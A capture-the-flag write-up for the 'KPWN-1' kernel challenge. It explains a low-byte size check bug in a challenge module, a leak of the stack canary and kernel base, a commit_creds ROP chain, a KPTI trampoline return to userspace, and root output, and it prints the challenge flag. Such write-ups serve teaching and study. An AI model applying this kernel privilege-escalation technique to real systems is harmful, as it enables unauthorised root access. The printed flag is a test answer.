# KPWN-1

**Flag:** `FENNEC{W3lc0m3_T0_K3rn31_3xp10itati0n_Br0th3r___D3dic4c3_F4tim4_F31_Gh4ybiy4}`

---

## The Bug

The challenge gives you a kernel module at `/dev/chall` with two ioctl commands — `CMD_READ` (`0xc0108000`) and `CMD_WRITE` (`0xc0108001`). The write handler has this check:

```c
if (0x40 < (byte)size)
    return -EINVAL;
```

It only checks the **low byte** of `size`. Pass `0x100` and the low byte is `0x00`, which is less than `0x40`, so it goes through. The actual buffer is 64 bytes, so sending 256 bytes gives you a clean stack overflow in kernel space.

The read side has the same issue — `CMD_READ` with `size = 0x100` happily reads 256 bytes off the kernel stack back to you, which is where the canary and a return address live.

---

## Recon

Open the device, call `CMD_READ` with a 256-byte buffer:

```
leak[10] = stack canary
leak[13] = return address  →  kbase = ret_addr - 0x54f442
```

From `kbase` you can resolve everything else:

```
pop rdi ; ret     →  kbase + 0x42e9a4
init_cred         →  kbase + 0x1c55480
commit_creds      →  kbase + 0x330130
KPTI trampoline   →  kbase + 0x1637
```

---

## Exploit

The plan is straightforward: overflow the stack with a ROP chain that calls `commit_creds(&init_cred)`, then use the KPTI trampoline to cleanly return to userspace.

Stack layout for the payload (offsets from buffer start):

```
[0x00 – 0x3f]  64 bytes of padding  (fills the buffer)
[0x40]         canary
[0x48]         saved rbx  (zero)
[0x50]         saved rbp  (zero)
[0x58]         pop rdi ; ret
[0x60]         &init_cred
[0x68]         commit_creds
[0x70]         KPTI trampoline  (kbase + 0x1637)
[0x78]         dummy / saved RDI
[0x80]         padding
[0x88]         RIP  →  win()
[0x90]         CS
[0x98]         RFLAGS
[0xa0]         RSP
[0xa8]         SS
```

The ROP chain is three gadgets: load `rdi` with `&init_cred`, call `commit_creds`, then jump into the KPTI trampoline with the iretq frame sitting right after it on the stack.

---

## The Two Things That Didn't Work (and why)

Getting the exploit to actually land took two non-obvious fixes.

### 1. The payload was being rejected

The first attempt sent the payload at its natural size — 168 bytes (`0xa8`). The size check reads the low byte: `0xa8 > 0x40`, so the driver returned `-EINVAL` and nothing happened. The fix is to always send exactly `0x100` bytes, zero-padding the remainder. Low byte of `0x100` is `0x00`, check passes.

```c
size_t send_sz = 0x100;
memset(p, 0, send_sz - sz);
struct ioctl_arg warg = { .buffer = payload, .size = send_sz };
ioctl(fd, CMD_WRITE, &warg);
```

### 2. Wrong KPTI entry point → double fault

The first working-ish attempt jumped to `kbase + 0x1653`. This is *past* the point where the trampoline switches `RSP` to the per-CPU trampoline page. What happens next:

1. CR3 gets flipped to user page tables
2. Code tries to `iretq` off the kernel stack
3. Kernel stack isn't mapped in user page tables
4. Double fault. Kernel panic.

The correct entry is `kbase + 0x1637` — `swapgs_restore_regs_and_return_to_usermode + 0x67`. At this offset the function hasn't switched stacks yet, so jumping here gives you the full sequence:

```asm
0x1637:  mov  rdi, rsp                ; stash our ROP stack pointer into rdi
0x163a:  mov  rsp, gs:cpu_tss_rw+4   ; switch to per-CPU trampoline stack
                                      ; this page is mapped in BOTH address spaces
0x1642:  push [rdi+0x30]             ; SS
0x1645:  push [rdi+0x28]             ; RSP
0x1648:  push [rdi+0x20]             ; RFLAGS
0x164b:  push [rdi+0x18]             ; CS
0x164e:  push [rdi+0x10]             ; RIP
0x1651:  push [rdi]                  ; dummy (saved RDI slot)
0x1653:  push rax
0x1654:  mov  rdi, cr3
0x1692:  mov  cr3, rdi               ; NOW switch page tables — safe,
                                      ; we're already on the trampoline stack
0x1695:  pop  rax
         pop  rdi
0x160a:  swapgs
0x16ca:  iretq                       ; land in win()
```

The key: the iretq frame gets copied onto the trampoline stack *before* CR3 is touched. By the time page tables switch, execution is on a stack that's accessible from both sides. Entering at `+0x83` (0x1653) skips that copy and leaves you executing off an unmapped stack.

iretq frame layout expected by the trampoline (placed right after the `kpti` pointer in the payload):

| offset | field | value |
|---|---|---|
| `+0x00` | dummy | `0` |
| `+0x08` | padding | `0` |
| `+0x10` | RIP | `&win` |
| `+0x18` | CS | `user_cs` |
| `+0x20` | RFLAGS | `user_rflags` |
| `+0x28` | RSP | `user_sp` |
| `+0x30` | SS | `user_ss` |

---

## Mitigations

| mitigation | notes |
|---|---|
| KASLR | Defeated — `CMD_READ` leaks a kernel pointer at a fixed stack offset |
| Stack canary | Defeated — same read, sits at `leak[10]` |
| KPTI | Handled — entering the trampoline at `+0x67` copies the iretq frame before CR3 switches |
| SMEP / SMAP | Not relevant — the exploit is pure kernel-text ROP, never jumps to userspace pages from ring 0 |

---

## Running It

```bash
gcc -o exploit exploit.c -static -no-pie
./exploit
```

Expected:

```
[*] CS=0x33 SS=0x2b RSP=0x... RFLAGS=0x246
[+] fd=3
[+] canary=0x...  ret=0x...  kbase=0x...
[+] pop_rdi=0x...
[*] Sending 256 bytes (low byte=0x00)
[*] EXPLOITING...

[+] RETURNED TO USERSPACE!
[+] UID: 0
[+] ROOT! Reading flag...
FENNEC{...}
#
```


## References

- kernel source — `arch/x86/entry/entry_64.S`, `swapgs_restore_regs_and_return_to_usermode`
- lkmidas — [Linux Kernel Pwn Part 1](https://lkmidas.github.io/posts/20210123-linux-kernel-pwn-part-1/)
- CTF Wiki — [ret2usr](https://ctf-wiki.org/pwn/linux/kernel-mode/exploitation/ret2usr/)
